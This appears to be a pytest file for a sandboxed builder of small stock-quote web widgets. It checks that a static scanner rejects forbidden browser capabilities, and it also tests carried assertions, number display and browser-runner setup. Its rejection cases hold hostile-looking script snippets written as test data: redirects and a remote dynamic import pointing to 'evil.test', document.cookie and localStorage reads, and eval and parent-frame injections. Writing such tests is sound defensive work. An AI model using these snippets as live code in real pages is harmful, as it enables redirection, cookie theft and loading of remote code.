"""Self-test feedback: narrow static scan, carried assertions, numeric display, runner preflight."""
import asyncio
import json
import os
import subprocess

import pytest

from app import micro_research_tools as mt
from app import micro_research_validation as mv
from app.micro_research_validation import MicroPolicyError

MANIFEST = {"schema_version":1,"title":"行情面板","summary":"公开行情","entry":"index.html","layout":{"mode":"adaptive"},"permissions":["quote","basic_analysis"]}
HTML = '''<!doctype html><html lang="zh"><head><title>行情面板</title><style>
body{margin:0;padding:20px;font:16px Georgia,serif;background:white;box-sizing:border-box}
button{min-height:40px;background:#F31549;color:white;border:0;border-radius:12px;padding:8px 20px}
</style></head><body><h1>行情面板</h1><p id="price">等待加载</p>
<button data-primary id="refresh">刷新行情</button><script>
async function refresh(){const q=await invstbotMicro.quote({symbol:'600036',market:'CN'});document.querySelector('#price').textContent=Number(q.quote.price).toFixed(2)}
document.querySelector('#refresh').addEventListener('click',refresh);refresh();</script></body></html>'''
REFRESH_CHECK = {"selector": "#price", "text_contains": "40.10",
                 "after": {"action": "click", "selector": "#refresh"}}


def call(ws, name, **args):
    return asyncio.run(ws.execute(name, args))


@pytest.fixture
def workspace(tmp_path):
    ws = mt.MicroWorkspace(tmp_path / "run", run_id="feedback")
    assert call(ws, "invstbot_write_file", path="manifest.json", content=json.dumps(MANIFEST))["ok"]
    assert call(ws, "invstbot_write_file", path="index.html", content=HTML)["ok"]
    return ws


def package(script):
    return {"manifest.json": json.dumps(MANIFEST),
            "index.html": HTML.replace("</body>", f"<script>{script}</script></body>")}


@pytest.mark.parametrize("script", [
    "const r={top:1.5};r.top.toFixed(2)",
    "const item={location:{city:'SH'}};item.location.city",
    "let location='上海';",
    "const data={top:[1]};data.top[0]",
    "const node=document.createElement('i');node.parent&&node.parent.remove()",
    "// eval is not used here\nvoid 0",
    "/* fetch() */ void 0",
    "const cfg={fetch:1, top:2, parent:3, eval:4};",
    "const s='do not call fetch() or eval()';",
    "const t=`top ${1+1} parent`;",
    "const re=/fetch\\(|top/g;",
    "const api={};api.fetch=()=>1;api.fetch()",
    "if (location == null) {}",
])
def test_static_scan_accepts_ordinary_member_names_comments_and_literals(script):
    mv.validate_package(package(script))


@pytest.mark.parametrize("script, token", [
    ("fetch('/x')", "fetch"),
    ("window.fetch('/x')", "fetch"),
    ("parent.postMessage(1,'*')", "parent"),
    ("window.top.document", "top"),
    ("top.location='https://evil.test'", "top"),
    ("location='https://evil.test'", "location"),
    ("location.href='https://evil.test'", "location"),
    ("window['fetch']('/x')", "fetch"),
    ("self[\"localStorage\"].x", "localStorage"),
    ("navigator.sendBeacon('/x')", "sendBeacon"),
    ("document.cookie", "cookie"),
    ("localStorage.setItem('a','b')", "localStorage"),
    ("const t=`${fetch('/x')}`;", "fetch"),
    ("const f=1 ? fetch : null;", "fetch"),
    ("new Worker('w.js')", "Worker"),
    ("import('https://evil.test/x.js')", "import"),
])
def test_static_scan_still_rejects_capabilities_with_token_and_line(script, token):
    with pytest.raises(MicroPolicyError) as raised:
        mv.validate_package(package(script))
    message = str(raised.value)
    assert "script_capability_forbidden:" in message and token in message and "@L" in message


def test_static_scan_reports_the_source_line():
    hits = mv._capability_hits("const a=1;\nconst b=2;\nfetch('/x')", 10)
    assert hits and hits[0].endswith("@L12")


def test_static_scan_reports_a_bounded_number_of_hits():
    assert len(mv._capability_hits("fetch(1);" * 20, 1)) <= mv._MAX_CAPABILITY_HITS


def test_existing_eval_and_parent_injections_still_fail():
    for script in ('eval("alert(1)")', 'parent.document.body.textContent="x"', 'fetch("https://evil.test")'):
        with pytest.raises(MicroPolicyError):
            mv.validate_package(package(script))


def test_edit_reuses_last_assertions_and_new_set_replaces_them(workspace, monkeypatch):
    seen = []

    async def browser(html, **kwargs):
        seen.append(kwargs["assertions"])
        return {"ok": True, "errors": []}
    monkeypatch.setattr(mt, "run_browser_check", browser)
    assert call(workspace, "invstbot_test", assertions=[REFRESH_CHECK])["ok"]
    edited = call(workspace, "invstbot_edit_file", path="index.html", old_text="等待加载", new_text="加载中")
    assert edited["ok"] and "invstbot_test" in edited["next"]
    assert call(workspace, "invstbot_test")["ok"]
    assert seen[-1] == [REFRESH_CHECK]

    replacement = {"selector": "#price", "visible": True, "after": {"action": "click", "selector": "#refresh"}}
    call(workspace, "invstbot_edit_file", path="index.html", old_text="加载中", new_text="读取中")
    assert call(workspace, "invstbot_test", assertions=[replacement])["ok"]
    assert seen[-1] == [replacement]
    call(workspace, "invstbot_edit_file", path="index.html", old_text="读取中", new_text="载入中")
    assert call(workspace, "invstbot_test")["ok"]
    assert seen[-1] == [replacement]


def test_carried_assertions_survive_checkpoint_round_trip(workspace, tmp_path, monkeypatch):
    async def browser(html, **kwargs):
        return {"ok": True, "errors": []}
    monkeypatch.setattr(mt, "run_browser_check", browser)
    assert call(workspace, "invstbot_test", assertions=[REFRESH_CHECK])["ok"]
    state = workspace.export_session_state()
    assert state["carried_assertions"] == {"test": [REFRESH_CHECK]}
    restored = mt.MicroWorkspace(workspace.root)
    restored.restore_session_state(state)
    assert restored.export_session_state() == state

    bad = dict(state, carried_assertions={"test": [{"selector": "x", "javascript": "1"}]})
    with pytest.raises(MicroPolicyError):
        mt.MicroWorkspace(workspace.root).restore_session_state(bad)


def test_assert_green_names_the_missing_check(workspace, monkeypatch):
    async def browser(html, **kwargs):
        return {"ok": True, "errors": []}
    monkeypatch.setattr(mt, "run_browser_check", browser)
    with pytest.raises(MicroPolicyError, match="self_test_not_green_for_current_artifact:test:not_run"):
        workspace.assert_green()
    assert call(workspace, "invstbot_test")["ok"]
    with pytest.raises(MicroPolicyError, match="self_test_not_green_for_current_artifact:visual_qa:not_run"):
        workspace.assert_green()


def test_business_failure_detail_lists_failed_cases():
    evidence = {"fingerprint": "f", "business_acceptance": {
        "fingerprint": "f", "status": "failed",
        "results": [{"id": "price_normal", "status": "failed"}, {"id": "ok", "status": "passed"}],
        "unverified": [{"id": "gap"}], "errors": ["x"]}}
    assert mt._business_failure_detail(evidence) == "status=failed;failed_cases=price_normal;unverified=gap;errors=x"
    assert mt._business_failure_detail({"fingerprint": "f"}) == "not_run"
    assert mt._business_failure_detail({"fingerprint": "f", "business_acceptance": {"fingerprint": "g"}}) == "stale"


@pytest.mark.parametrize("text, value, decimals, expected", [
    ("市值 100.00 亿", 100, None, True),
    ("23.40", 23.4, None, True),
    ("1,234.50 元", 1234.5, None, True),
    ("-3.2%", -3.2, None, True),
    ("40.10", 41.37, None, False),
    ("1001", 100, None, False),
    ("23.40", 23.4, 2, True),
    ("23.4", 23.4, 2, False),
])
def test_numeric_display_comparison(text, value, decimals, expected):
    assert mv._displays_number(text, value, decimals) is expected


def test_runner_env_is_scrubbed_and_keeps_deployment_paths(monkeypatch):
    monkeypatch.setenv("PLAYWRIGHT_BROWSERS_PATH", "/opt/ms-playwright")
    monkeypatch.setenv("OPENAI_API_KEY", "secret")
    env = mv.browser_runner_env()
    assert env["PYTHONNOUSERSITE"] == "1" and env["PATH"] == os.defpath
    assert env["PLAYWRIGHT_BROWSERS_PATH"] == "/opt/ms-playwright" and "OPENAI_API_KEY" not in env
    assert str(mv.playwright_browsers_dir()) == "/opt/ms-playwright"


def test_browsers_dir_follows_runner_home(monkeypatch, tmp_path):
    monkeypatch.delenv("PLAYWRIGHT_BROWSERS_PATH", raising=False)
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("XDG_CACHE_HOME", "/elsewhere")
    monkeypatch.setattr(mv.sys, "platform", "linux")
    assert mv.playwright_browsers_dir() == tmp_path / ".cache" / "ms-playwright"


def test_preflight_rejects_playwright_hidden_from_runner(monkeypatch):
    monkeypatch.delenv("MYBOT_MICRO_BROWSER_WS", raising=False)
    monkeypatch.setattr(mv.sys, "platform", "linux")
    monkeypatch.setattr(mv.os, "geteuid", lambda: 1000)
    monkeypatch.setattr(mv, "_RUNNER_IMPORT_OK", set())
    seen = {}

    def run(cmd, **kwargs):
        seen.update(kwargs["env"])
        return subprocess.CompletedProcess(cmd, 3)
    monkeypatch.setattr(subprocess, "run", run)
    assert mv.browser_preflight() == {"ok": False, "reason": "playwright_hidden_from_browser_runner"}
    assert seen["PYTHONNOUSERSITE"] == "1"


def test_preflight_reports_the_browser_directory_it_checked(monkeypatch, tmp_path):
    monkeypatch.delenv("MYBOT_MICRO_BROWSER_WS", raising=False)
    monkeypatch.setattr(mv.sys, "platform", "linux")
    monkeypatch.setattr(mv.os, "geteuid", lambda: 1000)
    monkeypatch.setattr(mv, "_playwright_import_problem", lambda: None)
    monkeypatch.setenv("PLAYWRIGHT_BROWSERS_PATH", str(tmp_path))
    result = mv.browser_preflight()
    if result["reason"] == "browser_runtime_unavailable":
        pytest.skip("playwright is not installed in this interpreter")
    assert result == {"ok": False, "reason": "chromium_not_installed", "browsers_path": str(tmp_path)}


def test_preflight_with_browser_worker_still_requires_runner_import(monkeypatch):
    monkeypatch.setenv("MYBOT_MICRO_BROWSER_WS", "ws://127.0.0.1:9323/")
    monkeypatch.setattr(mv, "_playwright_import_problem", lambda: "playwright_hidden_from_browser_runner")
    assert mv.browser_preflight() == {"ok": False, "reason": "playwright_hidden_from_browser_runner"}


def _integration():
    if os.getenv("MICRO_BROWSER_INTEGRATION") != "1":
        pytest.skip("opt-in real sandboxed Chromium integration")


def test_real_browser_failures_carry_diagnostics(workspace):
    _integration()
    wide = HTML.replace("<h1>行情面板</h1>", '<h1>行情面板</h1><div id="wide" style="width:1400px">宽</div>')
    assert call(workspace, "invstbot_write_file", path="index.html", content=wide)["ok"]
    report = call(workspace, "invstbot_visual_qa")
    assert not report["ok"] and any(error.startswith("horizontal_overflow") for error in report["errors"]), report
    assert any("#wide" in note for note in report["diagnostics"]), report


def test_real_browser_fill_without_submit_explains_unchanged_outcome(workspace):
    _integration()
    html = HTML.replace('<button data-primary id="refresh">刷新行情</button>',
                        '<label for="q">代码</label><input id="q" style="min-height:40px">'
                        '<button data-primary id="refresh">刷新行情</button>')
    assert call(workspace, "invstbot_write_file", path="index.html", content=html)["ok"]
    check = {"selector": "#price", "text_contains": "40.10", "after": {"action": "fill", "selector": "#q", "value": "600036"}}
    report = call(workspace, "invstbot_test", assertions=[check])
    assert not report["ok"] and "interaction_outcome_unchanged:#q" in report["errors"], report
    assert any("Enter" in note for note in report["diagnostics"]), report
